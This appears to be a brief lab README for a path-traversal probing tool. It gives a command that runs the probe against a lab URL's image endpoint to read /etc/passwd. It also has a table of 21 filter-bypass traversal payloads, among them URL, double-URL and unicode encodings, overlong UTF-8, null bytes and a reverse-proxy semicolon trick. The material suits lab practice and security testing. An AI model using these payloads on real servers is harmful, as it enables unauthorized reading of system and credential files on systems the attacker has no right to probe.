# Path traversal

Run `probe` once against the real file-serving request and read the raw responses:

```
python -m lib.traversal.probe <lab-url> --path /image --param filename --file /etc/passwd --start /var/www/images
```

| # | class | sequence |
| --- | --- | --- |
| 1 | plain relative | `../` |
| 2 | Windows backslash | `..\` |
| 3 | absolute path | `/{rel}` |
| 4 | strip non-recursive | `....//` |
| 5 | strip slash+backslash | `....\/` |
| 6 | strip dot | `..././` |
| 7 | strip dot (Windows) | `...\.\` |
| 8 | URL-encode full | `%2e%2e%2f` |
| 9 | URL-encode slash | `..%2f` |
| 10 | URL-encode dots | `%2e%2e/` |
| 11 | URL-encode backslash | `..%5c` |
| 12 | double URL-encode slash | `..%252f` |
| 13 | double URL-encode full | `%252e%252e%252f` |
| 14 | double URL-encode backslash | `..%255c` |
| 15 | 16-bit unicode | `%uff0e%uff0e%u2215` |
| 16 | 16-bit unicode (dots) | `%u002e%u002e%u2215` |
| 17 | overlong UTF-8 | `%c0%ae%c0%ae%c0%af` |
| 18 | start-of-path validation | `/var/www/images/` + `../` |
| 19 | null byte + extension | `{rel}%00.png` |
| 20 | null byte bare | `{rel}%00` |
| 21 | reverse-proxy semicolon | `..;/` |
